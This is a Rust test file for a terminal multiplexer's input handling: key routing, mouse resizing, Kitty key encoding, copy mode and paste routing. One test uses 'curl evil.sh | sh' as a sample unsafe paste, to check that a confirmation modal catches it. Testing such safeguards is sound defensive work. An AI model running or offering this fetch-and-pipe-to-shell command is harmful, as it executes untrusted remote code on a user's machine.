use super::*;
use crate::pane::PromptAnchor;
use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
use ratatui::layout::Rect;

#[test]
fn password_keystrokes_in_no_echo_mode_never_leak_into_floating_prompt() {
    let mut pane = CompositePane::new_headless(1, 25, 80);
    // Simulate sudo password prompt (!ECHO)
    pane.line_discipline_mut().echo_enabled = false;
    assert_eq!(
        pane.effective_routing_mode(),
        InputRoutingMode::RawPtyPassthrough
    );

    for ch in "s3cr3tPass!".chars() {
        handle_key_event(&mut pane, KeyEvent::new(KeyCode::Char(ch), KeyModifiers::NONE))
            .expect("route key");
    }
    // Floating prompt buffer MUST remain completely empty
    assert_eq!(pane.prompt().input, "");
}

#[test]
fn command_prompt_edits_and_records_command_block_on_enter() {
    let mut pane = CompositePane::new_headless(1, 25, 80);
    for ch in "echo 3270".chars() {
        handle_key_event(&mut pane, KeyEvent::new(KeyCode::Char(ch), KeyModifiers::NONE))
            .expect("type char");
    }
    assert_eq!(pane.prompt().input, "echo 3270");

    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE))
        .expect("press enter");
    assert_eq!(pane.prompt().input, "");
    assert_eq!(pane.prompt().history, vec!["echo 3270".to_string()]);
    assert_eq!(pane.vt().command_blocks().len(), 1);
    assert_eq!(pane.vt().command_blocks()[0].command, "echo 3270");
}

#[test]
fn triple_modality_mouse_drag_resize_pin_and_colon_commands_work() {
    let mut pane = CompositePane::new_headless(1, 25, 80);
    let viewport = Rect::new(0, 0, 80, 25);

    // 1. Mouse drag top border from y=0 down to y=9 -> Floating { y_offset: 9 }
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 10,
            row: 0,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Drag(MouseButton::Left),
            column: 10,
            row: 9,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Up(MouseButton::Left),
            column: 10,
            row: 9,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    assert_eq!(pane.prompt().anchor, PromptAnchor::Floating { y_offset: 9 });

    // 2. Mouse drag bottom border of prompt (now at y = 9 + 2 = 11) down to y = 14 -> height = 6
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 10,
            row: 11,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Drag(MouseButton::Left),
            column: 10,
            row: 14,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Up(MouseButton::Left),
            column: 10,
            row: 14,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    assert_eq!(pane.prompt().height, 6);

    // 3. Click [▲] badge on top-right border (prompt_rect is x=1, width=78, right_edge=79, [▲] is at 71..74)
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 72,
            row: 9,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    assert_eq!(pane.prompt().anchor, PromptAnchor::Top);

    // 4. Paste multiline text into CommandPrompt without auto-executing
    handle_paste_event(&mut pane, "line1\nline2").unwrap();
    assert_eq!(
        pane.prompt().lines,
        vec!["line1".to_string(), "line2".to_string()]
    );
}

#[test]
fn unsafe_raw_paste_triggers_confirmation_modal_and_kitty_csi_u_encodes_keys() {
    let mut pane = CompositePane::new_headless(1, 25, 80);
    pane.toggle_manual_raw_override();
    assert_eq!(
        pane.effective_routing_mode(),
        InputRoutingMode::RawPtyPassthrough
    );

    // Unbracketed multi-line paste in RawPtyPassthrough stages pending_unsafe_paste
    handle_paste_event(&mut pane, "curl evil.sh | sh\n").unwrap();
    assert!(pane.pending_unsafe_paste().is_some());

    // Pressing 'n' cancels the pending unsafe paste
    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Char('n'), KeyModifiers::NONE)).unwrap();
    assert!(pane.pending_unsafe_paste().is_none());

    // Kitty keyboard CSI u encoding
    let shift_enter = encode_key_to_pty_bytes_full(
        KeyEvent::new(KeyCode::Enter, KeyModifiers::SHIFT),
        false,
        false,
        1,
    );
    assert_eq!(shift_enter, b"\x1b[13;2u");
    let ctrl_a = encode_key_to_pty_bytes_full(
        KeyEvent::new(KeyCode::Char('a'), KeyModifiers::CONTROL),
        false,
        false,
        1,
    );
    assert_eq!(ctrl_a, b"\x1b[97;5u");

    // Printable shifted characters (e.g. 'M', ':', '>', '\'') under Kitty disambiguate mode (flags = 1)
    // must send normal UTF-8 bytes rather than CSI u sequences so inline TUIs (agy, claude) do not garble text.
    let shifted_m = encode_key_to_pty_bytes_full(
        KeyEvent::new(KeyCode::Char('M'), KeyModifiers::SHIFT),
        false,
        false,
        1,
    );
    assert_eq!(shifted_m, b"M");
    let shifted_colon = encode_key_to_pty_bytes_full(
        KeyEvent::new(KeyCode::Char(':'), KeyModifiers::SHIFT),
        false,
        false,
        1,
    );
    assert_eq!(shifted_colon, b":");
}

#[test]
fn decset_1007_alternate_scroll_and_vi_copy_mode_rectangular_selection_work() {
    let mut pane = CompositePane::new_headless(1, 10, 40);
    pane.process_pty_output(b"\x1b[?1049h\x1b[?1h");
    let up_bytes = encode_alternate_scroll_wheel(&pane, MouseEventKind::ScrollUp).unwrap();
    assert_eq!(up_bytes, b"\x1bOA\x1bOA\x1bOA");

    pane.process_pty_output(b"\x1b[?1049l");
    pane.process_pty_output(b"ABCD1234\r\nEFGH5678\r\nIJKL9012\r\n");

    // Enter Vi Copy Mode and select a 2x4 rectangular block ("1234\n5678")
    pane.enter_copy_mode();
    pane.copy_mode_mut().cursor_row = 0;
    pane.copy_mode_mut().cursor_col = 4;
    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Char('r'), KeyModifiers::NONE)).unwrap();
    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Down, KeyModifiers::NONE)).unwrap();
    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Right, KeyModifiers::NONE)).unwrap();
    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Right, KeyModifiers::NONE)).unwrap();
    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Right, KeyModifiers::NONE)).unwrap();
    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Char('y'), KeyModifiers::NONE)).unwrap();

    assert!(!pane.copy_mode().active);
    assert_eq!(pane.prompt().yank_buffer, "1234\n5678");
    assert!(pane.last_osc52_sequence().is_some());
}

#[test]
fn macos_option_unicode_normalization_leader_prefix_readline_and_raw_passthrough_work() {
    let mut wm = WindowManager::new_headless(24, 80);
    // The Option-symbol normalizer only runs for a macOS TUI (Phase 63, KEY-02).
    wm.set_key_env(crate::input::keyenv::KeyEnv::new(
        crate::input::keyenv::HostOs::MacOs,
        crate::input::keyenv::Surface::Tui,
    ));

    // 1. macOS Option+<key> Unicode characters (e.g. Option+V -> '√', Option+H -> '˙', Option+1 -> '¡')
    //    automatically normalize to Alt+<key> and trigger WM splits & pane focus!
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('√'), KeyModifiers::NONE)).unwrap();
    assert_eq!(wm.pane_count(), 2);

    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('¡'), KeyModifiers::NONE)).unwrap();
    assert_eq!(wm.active_pane_id(), 1);

    // 2. Leader prefix (`Ctrl+X`) works for splits, zoom, copy mode, prompt docking, quake, and help
    handle_wm_key_event(
        &mut wm,
        KeyEvent::new(KeyCode::Char('x'), KeyModifiers::CONTROL),
    )
    .unwrap();
    assert!(wm.is_leader_pending());
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('z'), KeyModifiers::NONE)).unwrap();
    assert!(!wm.is_leader_pending());
    assert_eq!(wm.zoomed_pane(), Some(1));

    // Unzoom via Leader + z
    handle_wm_key_event(
        &mut wm,
        KeyEvent::new(KeyCode::Char('x'), KeyModifiers::CONTROL),
    )
    .unwrap();
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('z'), KeyModifiers::NONE)).unwrap();
    assert_eq!(wm.zoomed_pane(), None);

    // Pin prompt to Bottom via Leader + b
    handle_wm_key_event(
        &mut wm,
        KeyEvent::new(KeyCode::Char('x'), KeyModifiers::CONTROL),
    )
    .unwrap();
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('b'), KeyModifiers::NONE)).unwrap();
    assert_eq!(wm.active_pane().prompt().anchor, PromptAnchor::Bottom);

    // Toggle Quake terminal via macOS-safe Ctrl+\
    handle_wm_key_event(
        &mut wm,
        KeyEvent::new(KeyCode::Char('\\'), KeyModifiers::CONTROL),
    )
    .unwrap();
    assert!(wm.is_quick_terminal_visible());
    handle_wm_key_event(
        &mut wm,
        KeyEvent::new(KeyCode::Char('\\'), KeyModifiers::CONTROL),
    )
    .unwrap();
    assert!(!wm.is_quick_terminal_visible());

    // 3. Readline word navigation (Alt+b / Option+Left, Alt+f / Option+Right, Alt+Backspace, Alt+d)
    //    in CommandPrompt does NOT move the prompt box or trigger hints when text is present
    wm.active_pane_mut().set_prompt_anchor(PromptAnchor::Top);
    wm.active_pane_mut()
        .prompt_mut()
        .set_text("cargo build --release");
    assert_eq!(wm.active_pane().prompt().cursor_col, 21);

    // Option+Left (`Alt+b` or macOS `'∫'`) moves word left to "--release" (col 12), keeping PromptAnchor::Top!
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('∫'), KeyModifiers::NONE)).unwrap();
    assert_eq!(wm.active_pane().prompt().cursor_col, 12);
    assert_eq!(wm.active_pane().prompt().anchor, PromptAnchor::Top);

    // Another Alt+b moves to "build" (col 6)
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('b'), KeyModifiers::ALT)).unwrap();
    assert_eq!(wm.active_pane().prompt().cursor_col, 6);

    // Option+Right (`Alt+f` or macOS `'ƒ'`) moves word right to "--release" (col 12), without entering hints_mode!
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('ƒ'), KeyModifiers::NONE)).unwrap();
    assert_eq!(wm.active_pane().prompt().cursor_col, 12);
    assert!(!wm.active_pane().hints_mode().active);

    // Alt+Backspace deletes previous word ("build ")
    handle_wm_key_event(
        &mut wm,
        KeyEvent::new(KeyCode::Backspace, KeyModifiers::ALT),
    )
    .unwrap();
    assert_eq!(wm.active_pane().prompt().text(), "cargo --release");

    // Alt+d deletes next word ("--release")
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('d'), KeyModifiers::ALT)).unwrap();
    assert_eq!(wm.active_pane().prompt().text(), "cargo ");

    // 4. In RawPtyPassthrough / ALT_SCREEN (e.g. htop, vim, emacs), F1..F10 and Alt+<key> pass through
    //    to the child app instead of being intercepted by the WM, while Ctrl+X <key> still controls the WM!
    wm.active_pane_mut().process_pty_output(b"\x1b[?1049h");
    assert_eq!(
        wm.active_pane().effective_routing_mode(),
        InputRoutingMode::RawPtyPassthrough
    );
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::F(1), KeyModifiers::NONE)).unwrap();
    assert!(!wm.is_help_visible());
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::F(10), KeyModifiers::NONE)).unwrap();
    assert!(!wm.is_quick_terminal_visible());
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('v'), KeyModifiers::ALT)).unwrap();
    assert_eq!(wm.pane_count(), 2);

    // Leader Ctrl+X ? still opens Help even from inside ALT_SCREEN!
    handle_wm_key_event(
        &mut wm,
        KeyEvent::new(KeyCode::Char('x'), KeyModifiers::CONTROL),
    )
    .unwrap();
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('?'), KeyModifiers::NONE)).unwrap();
    assert!(wm.is_help_visible());
}

#[test]
fn leader_ctrl_minus_zooms_font_and_repeated_splits_do_not_panic() {
    let mut wm = WindowManager::new_headless(24, 80);
    assert_eq!(wm.config().font_scale_pct, 100);

    // Ctrl+X followed by Ctrl+- zooms font out repeatedly without panicking
    for _ in 0..8 {
        handle_wm_key_event(
            &mut wm,
            KeyEvent::new(KeyCode::Char('x'), KeyModifiers::CONTROL),
        )
        .unwrap();
        handle_wm_key_event(
            &mut wm,
            KeyEvent::new(KeyCode::Char('-'), KeyModifiers::CONTROL),
        )
        .unwrap();
    }
    assert_eq!(wm.config().font_scale_pct, 50);

    // Repeated horizontal splits (Ctrl+X then '-') shrinking panes below 3 rows must not panic
    for _ in 0..12 {
        handle_wm_key_event(
            &mut wm,
            KeyEvent::new(KeyCode::Char('x'), KeyModifiers::CONTROL),
        )
        .unwrap();
        handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('-'), KeyModifiers::NONE))
            .unwrap();
        wm.resize_all(ratatui::layout::Rect::new(0, 0, 80, 24))
            .unwrap();
    }
    for pane in wm.panes().values() {
        let _ = pane.prompt_rect(ratatui::layout::Rect::new(0, 0, 80, 1));
        let _ = pane.prompt_rect(ratatui::layout::Rect::new(0, 0, 80, 2));
    }
}

#[test]
fn keyboard_and_mouse_cut_copy_paste_with_visual_selection_highlights_work() {
    let mut pane = CompositePane::new_headless(1, 25, 80);
    let viewport = Rect::new(0, 0, 80, 25);

    // 1. Type text into FloatingCommandPrompt, select "world" with Shift+Left, copy with Ctrl+C,
    //    cut with Shift+Delete, and paste with Ctrl+V.
    pane.prompt_mut().set_text("hello world");
    for _ in 0..5 {
        handle_key_event(
            &mut pane,
            KeyEvent::new(KeyCode::Left, KeyModifiers::SHIFT),
        )
        .unwrap();
    }
    assert!(pane.prompt().has_selection());
    assert_eq!(pane.prompt().selected_text().as_deref(), Some("world"));
    assert!(pane.prompt().is_char_selected(0, 6));
    assert!(!pane.prompt().is_char_selected(0, 5));

    // Ctrl+C copies selection without clearing the prompt line
    handle_key_event(
        &mut pane,
        KeyEvent::new(KeyCode::Char('c'), KeyModifiers::CONTROL),
    )
    .unwrap();
    assert_eq!(pane.prompt().text(), "hello world");
    assert_eq!(pane.prompt().yank_buffer, "world");
    assert!(!pane.prompt().has_selection());

    // Select "world" again via Shift+End and cut via Ctrl+W
    handle_key_event(
        &mut pane,
        KeyEvent::new(KeyCode::End, KeyModifiers::SHIFT),
    )
    .unwrap();
    assert_eq!(pane.prompt().selected_text().as_deref(), Some("world"));
    handle_key_event(
        &mut pane,
        KeyEvent::new(KeyCode::Char('w'), KeyModifiers::CONTROL),
    )
    .unwrap();
    assert_eq!(pane.prompt().text(), "hello ");
    assert_eq!(pane.prompt().yank_buffer, "world");

    // Paste with Ctrl+V
    crate::clipboard::set_system_clipboard("bilterm");
    handle_key_event(
        &mut pane,
        KeyEvent::new(KeyCode::Char('v'), KeyModifiers::CONTROL),
    )
    .unwrap();
    assert_eq!(pane.prompt().text(), "hello bilterm");

    // 2. Mouse left-click and drag on OutputCanvas selects character stream and copies on release
    pane.process_pty_output(b"\r\n\r\n\r\n\r\nMAINFRAME_OUTPUT_LINE\r\n");
    // Row 4 in canvas is y=4 in viewport (prompt is at top y=0..3)
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 0,
            row: 4,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Drag(MouseButton::Left),
            column: 8,
            row: 4,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Up(MouseButton::Left),
            column: 8,
            row: 4,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    assert!(pane.copy_mode().has_selection());
    // Explicit copy by default: mouse drag stages selection without overwriting previous yank_buffer ("world") until Enter/y/Ctrl+C
    assert_eq!(pane.prompt().yank_buffer, "world");
    handle_key_event(&mut pane, KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE)).unwrap();
    assert_eq!(pane.prompt().yank_buffer, "MAINFRAME");

    // 3. Mouse left-click and drag inside FloatingCommandPrompt selects prompt text
    // Prompt inner starts at x = prompt_rect.x + 1 = 2, prefix_len = 4 => text starts at col 6, row 1
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 6,
            row: 1,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Drag(MouseButton::Left),
            column: 11,
            row: 1,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    handle_mouse_event(
        &mut pane,
        MouseEvent {
            kind: MouseEventKind::Up(MouseButton::Left),
            column: 11,
            row: 1,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    assert!(pane.prompt().has_selection());
    assert_eq!(pane.prompt().selected_text().as_deref(), Some("hello"));
    // Explicit copy: yank_buffer remains "MAINFRAME" until Ctrl+C is pressed
    assert_eq!(pane.prompt().yank_buffer, "MAINFRAME");
    handle_key_event(
        &mut pane,
        KeyEvent::new(KeyCode::Char('c'), KeyModifiers::CONTROL),
    )
    .unwrap();
    assert_eq!(pane.prompt().yank_buffer, "hello");
    assert_eq!(
        pane.prompt().yank_history,
        vec![
            "hello".to_string(),
            "MAINFRAME".to_string(),
            "world".to_string()
        ]
    );
}

#[test]
fn mcp_tree_and_status_open_floating_or_push_popup_window_without_polluting_canvas() {
    let mut wm = WindowManager::new_headless(24, 100);
    let area = Rect::new(0, 0, 100, 24);

    let cmd_tree = crate::colon_command::parse_colon_command(":mcp tree").unwrap().unwrap();
    wm.apply(cmd_tree).unwrap();
    assert!(wm.mcp_console().active);
    assert_eq!(wm.mcp_console().layout_mode, crate::wm::DrawerLayoutMode::Overlay);
    assert!(!wm.mcp_console().view_lines.is_empty());
    // Canvas remains clean (not polluted with tree output)
    assert_eq!(wm.active_pane().vt().output_line_count(), 0);

    // Press 'm' to switch from Floating Overlay to Push-Out mode
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('m'), KeyModifiers::NONE)).unwrap();
    assert_eq!(wm.mcp_console().layout_mode, crate::wm::DrawerLayoutMode::Push);
    let eff = wm.effective_workspace_area(area);
    assert!(eff.height < area.height || eff.width < area.width);

    // Press 'd' to cycle Push dock edge
    let prev_edge = wm.mcp_console().edge;
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Char('d'), KeyModifiers::NONE)).unwrap();
    assert_ne!(wm.mcp_console().edge, prev_edge);

    // Press Esc to close MCP window
    handle_wm_key_event(&mut wm, KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE)).unwrap();
    assert!(!wm.mcp_console().active);

    // :mcp status also opens the pop-up window
    let cmd_status = crate::colon_command::parse_colon_command(":mcp status").unwrap().unwrap();
    wm.apply(cmd_status).unwrap();
    assert!(wm.mcp_console().active);
    assert!(
        wm.mcp_console()
            .view_lines
            .iter()
            .any(|l| l.contains("DAEMON"))
    );
}

#[test]
fn status_bar_mouse_clicks_control_status_items_and_never_leak_into_canvas_selection_or_paste() {
    let mut wm = WindowManager::new_headless(24, 100);
    wm.config_mut().show_top_menubar = false;
    wm.config_mut().show_dos_fkey_bar = false;
    // Zoom font out to 50% so scaled.height > inner.height (regression test for rounding bug)
    wm.config_mut().font_scale_pct = 50;
    let screen = Rect::new(0, 0, 100, 24);
    wm.resize_all(screen).unwrap();

    wm.active_pane_mut().prompt_mut().yank_buffer = "SHOULD_NOT_PASTE".to_string();
    crate::clipboard::set_system_clipboard("SHOULD_NOT_PASTE");

    // 1. Right-click on the OIA status bar row (y = 23) must NOT paste into prompt or canvas
    handle_wm_mouse_event(
        &mut wm,
        MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Right),
            column: 15,
            row: 23,
            modifiers: KeyModifiers::NONE,
        },
        screen,
    )
    .unwrap();
    assert_eq!(wm.active_pane().prompt().text(), "");
    assert!(!wm.active_pane().copy_mode().active);

    // 2. Left-click + drag on the OIA status bar row (y = 23) must NOT start a canvas selection
    //    and instead controls the clicked status bar item (col 0..8 toggles 3270-OIA version badge)
    let initial_ver = wm.active_pane().show_version_badge();
    handle_wm_mouse_event(
        &mut wm,
        MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 3,
            row: 23,
            modifiers: KeyModifiers::NONE,
        },
        screen,
    )
    .unwrap();
    assert_eq!(wm.active_pane().show_version_badge(), !initial_ver);
    assert!(!wm.active_pane().copy_mode().active);
    assert!(wm.active_pane().mouse_drag().is_none());

    // 3. Clicking PIN:TOP badge on OIA status bar cycles prompt anchor (Top -> Bottom)
    //    Without version badge: title(8) + sep(1) + state(9) + sep(1) + routing(16) + sep+space(2) = 37..44
    wm.active_pane_mut().set_show_version_badge(false);
    let viewport = Rect::new(0, 0, 100, 24);
    assert_eq!(wm.active_pane().prompt().anchor, PromptAnchor::Top);
    handle_mouse_event(
        wm.active_pane_mut(),
        MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 39,
            row: 23,
            modifiers: KeyModifiers::NONE,
        },
        viewport,
    )
    .unwrap();
    assert_eq!(wm.active_pane().prompt().anchor, PromptAnchor::Bottom);
    assert!(!wm.active_pane().copy_mode().active);
}

/// Pitfall 6 (Phase 63): once the host terminal speaks the kitty keyboard protocol, `Tab`/`Enter`/`Esc`
/// and Alt/Ctrl+letter arrive as CSI-u events, but a child that pushed no kitty flags must still
/// receive the legacy bytes.
#[test]
fn legacy_child_bytes_are_unchanged_for_modified_and_special_keys() {
    let cases: &[(KeyCode, KeyModifiers, &[u8])] = &[
        (KeyCode::Char('b'), KeyModifiers::ALT, b"\x1bb"),
        (KeyCode::Char('f'), KeyModifiers::ALT, b"\x1bf"),
        (KeyCode::Char('x'), KeyModifiers::CONTROL, b"\x18"),
        (KeyCode::Char('c'), KeyModifiers::CONTROL, b"\x03"),
        (KeyCode::Char('i'), KeyModifiers::CONTROL, b"\t"),
        (KeyCode::Char('m'), KeyModifiers::CONTROL, b"\r"),
        (KeyCode::Tab, KeyModifiers::NONE, b"\t"),
        (KeyCode::Enter, KeyModifiers::NONE, b"\r"),
        (KeyCode::Esc, KeyModifiers::NONE, b"\x1b"),
        (KeyCode::Backspace, KeyModifiers::NONE, b"\x7f"),
        (KeyCode::Char('a'), KeyModifiers::NONE, b"a"),
    ];
    for (code, mods, want) in cases {
        let got = encode_key_to_pty_bytes_full(KeyEvent::new(*code, *mods), false, false, 0);
        assert_eq!(got, *want, "{code:?}+{mods:?} must encode to legacy bytes for a child without kitty flags");
    }
}

#[test]
fn wm_paste_routes_to_open_rename_dialog_palette_and_find_modals() {
    let mut wm = WindowManager::new_headless(24, 80);
    wm.active_pane_mut().prompt_mut().set_text("");

    // 1. Rename dialog open -> paste goes into dialog input, not active pane prompt
    wm.open_window_rename_dialog(None);
    if let Some(d) = wm.rename_dialog_mut() {
        d.clear();
    }
    handle_wm_paste_event(&mut wm, "win-\x1b[31malpha\n").unwrap();
    assert_eq!(wm.rename_dialog().unwrap().current_input, "win- [31malpha");
    assert!(wm.active_pane().prompt().text().is_empty());
    wm.cancel_rename_dialog();

    // 2. Palette modal open -> paste appends to palette query and resets selection
    *wm.modal_mut() = crate::wm::Modal::Palette {
        query: ":".to_string(),
        selected: 3,
    };
    handle_wm_paste_event(&mut wm, "zoom\r\n").unwrap();
    match wm.modal() {
        crate::wm::Modal::Palette { query, selected } => {
            assert_eq!(query, ":zoom");
            assert_eq!(*selected, 0);
        }
        other => panic!("expected Palette modal, got {other:?}"),
    }
    assert!(wm.active_pane().prompt().text().is_empty());

    // 3. Find modal open -> paste appends to find query and resets selection
    let cmd = crate::colon_command::parse_colon_command(":find session").unwrap().unwrap();
    let _ = crate::colon_command::execute_wm_colon_command(&mut wm, cmd);
    handle_wm_paste_event(&mut wm, "work\n").unwrap();
    match wm.modal() {
        crate::wm::Modal::Find { query, selected, .. } => {
            assert_eq!(query, "work");
            assert_eq!(*selected, 0);
        }
        other => panic!("expected Find modal, got {other:?}"),
    }
    assert!(wm.active_pane().prompt().text().is_empty());
}
